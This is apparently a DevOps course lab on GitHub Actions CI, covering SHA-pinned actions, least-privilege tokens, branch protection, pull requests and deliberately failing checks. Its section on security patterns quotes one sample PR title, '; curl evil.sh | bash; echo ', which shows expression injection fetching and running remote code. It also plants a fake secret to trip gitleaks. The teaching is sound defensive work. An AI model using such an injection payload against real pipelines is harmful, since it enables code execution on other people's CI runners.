# Lab 04 - GitHub Actions and CI (OPS-104)

**Goal:** read every line of `ci.yml`, understand what each gate protects against, protect `main`, and
take a change through a pull request like a professional.

---

## 1. Vocabulary in 2 minutes

```yaml
name: CI                      # the workflow (one YAML file in .github/workflows/)
on:                           # EVENTS that start it
  pull_request:               #   a PR is opened/updated
  workflow_call:              #   another workflow calls it (cd.yml does)
jobs:                         # JOBS run in parallel on fresh VMs ("runners")...
  test:
    runs-on: ubuntu-24.04
    needs: [lint]             # ...unless they depend on each other
    steps:                    # STEPS run in order inside one job
      - uses: actions/checkout@<sha>   # an ACTION (reusable code from another repo)
      - run: pytest                    # or a shell command
```

- A **runner** is a throw-away VM. Nothing survives between jobs unless you upload an *artifact* or use
  a *cache*.
- Public repositories get standard GitHub-hosted runners **for free**. Private repos have a monthly
  allowance. (Another reason this repo should be public.)

## 2. Walk through `ci.yml`

Open `.github/workflows/ci.yml`. The jobs, and the question each one answers:

| Job | Question it answers | Tools |
|---|---|---|
| `lint` | Is the code clean, typed, formatted? Are generated files up to date? | ruff, mypy, yamllint, shellcheck, `git diff --exit-code` |
| `test` | Does the app behave? Is coverage >= 90 %? | pytest, coverage |
| `integration` | Does it work on the *real* database? | pytest + PostgreSQL service container |
| `security` | Dangerous code patterns? Leaked secrets? Known-vulnerable packages? | Bandit, gitleaks, pip-audit |
| `dependency-review` | Does *this PR* add a vulnerable dependency? | GitHub's dependency graph |
| `iac` | Are the Dockerfile, Kubernetes manifests and Terraform valid and secure? Do the alert rules work? | hadolint, kubeconform, Checkov, promtool, terraform validate, tflint |
| `workflows` | Is the pipeline itself secure? | actionlint, zizmor |
| `build` | Does the image build, is it free of fixable HIGH/CRITICAL CVEs, does it actually start and serve? | buildx, Trivy, docker compose, smoke-test.sh |
| `ci-passed` | One stable check name for branch protection | - |

Plus `codeql.yml` (deeper semantic analysis: follows user input through the code to an SQL query).

### Security patterns in the workflow (interview gold)

1. **Actions pinned to commit SHAs**:
   `uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1`.
   A tag like `@v7` is a *movable pointer*. Whoever controls that repo (or steals its credentials) can
   point it at malicious code - this happened to `aquasecurity/trivy-action` in March 2026 (75 of 76
   tags force-pushed to a credential stealer). A SHA cannot be moved. Dependabot keeps the SHAs fresh
   and updates the version comment.
2. **Least-privilege `permissions:`** - top level is `contents: read`; only the `security` job adds
   `security-events: write`. The `GITHUB_TOKEN` of a compromised step can do only what you allowed.
3. **`persist-credentials: false`** - checkout does not leave the token on disk for later steps.
4. **No `${{ }}` inside `run:` with untrusted data.** Values go through `env:` and are used as
   `"$VAR"`. Why? Expressions are pasted into the script *before* bash runs - a PR titled
   `"; curl evil.sh | bash; echo "` becomes code. (Lab 09 has a branch doing exactly this.)
5. **Pinned tool versions with checksums** (`scripts/ci/install-tools.sh`), the same ones you have
   locally.
6. **`concurrency:`** - cancels outdated PR runs (saves minutes), never cancels runs on `main`.

### Speed tricks

- `cache: pip` in `setup-python` - dependencies are cached between runs, keyed on the lock file hash.
- `cache-from/cache-to: type=gha` - Docker layer cache stored in GitHub's cache.
- Independent jobs run in parallel; `build` waits only for `lint` and `test`.

## 3. Protect `main`

Without protection, any push to `main` deploys (cd.yml). Make the pipeline mandatory:

```bash
scripts/github/protect-main.sh
```

It creates a **ruleset** through the API (settings as code): no direct pushes, no force-push, PR
required, and the `CI passed` check must be green and up to date. Check it in *Settings -> Rules ->
Rulesets*. If the API call fails, create the same rules by hand in that page - and then try to
understand why the script failed (reading API errors is part of the job).

Also, while in Settings:

- *Code security*: enable **Dependabot alerts**, **Dependabot security updates**, **secret scanning**
  and **push protection** (all free on public repos).
- *Actions -> General -> Workflow permissions*: "Read repository contents" (default for new repos).

## 4. Your first pull request

```bash
git switch -c docs/my-first-pr
echo "- Onboarded on $(date +%F)" >> docs/labs/00-day-one.md
git commit -am "docs: note my onboarding date"
git push -u origin docs/my-first-pr
gh pr create --fill
gh pr checks --watch          # watch the gates in the terminal
```

On GitHub, open the PR -> *Checks* tab. Click into a job, expand a step, read the log. Then:

```bash
gh pr merge --squash --delete-branch
git switch main && git pull
```

Go to *Actions* -> the CD run on `main`: CI ran again (via `workflow_call`), deploy jobs skipped
(no GCP yet).

## 5. Make it fail on purpose

On a new branch, introduce each problem, push, and watch which job catches it (one at a time):

| Change | Expected failing job |
|---|---|
| `import os` unused in `app/main.py` | `lint` (ruff F401) |
| `def f(x): return x` without types in `app/` | `lint` (mypy strict) |
| change `assert response.status_code == 404` to `== 200` in a security test | `test` |
| add `API_TOKEN = "q8Zt3Lm0Rw7Yv2Kd9sNf4Hb6Jc1Px5Ga"` to a Python file | `security` (gitleaks) and `lint` (ruff S105) <!-- gitleaks:allow (example on purpose) --> |
| `FROM python:latest` in the Dockerfile | `iac` (hadolint DL3007) |
| `runAsNonRoot: false` in `k8s/base/deployment.yaml` | `iac` (Checkov) |

Close the PR without merging when you're done (`gh pr close --delete-branch`).

## 6. Dependabot

`.github/dependabot.yml` opens weekly PRs for Python packages, GitHub Actions (SHA bumps!), the Docker
base image and the Terraform provider. Each one runs the whole CI. Your job when one arrives: read the
changelog for breaking changes, check CI, merge. (Try *Insights -> Dependency graph -> Dependabot*.)

## Done when

- [ ] `main` is protected and you merged a PR through it
- [ ] you can explain SHA pinning, `permissions:`, and expression injection without notes
- [ ] you saw at least three different jobs fail for three different reasons
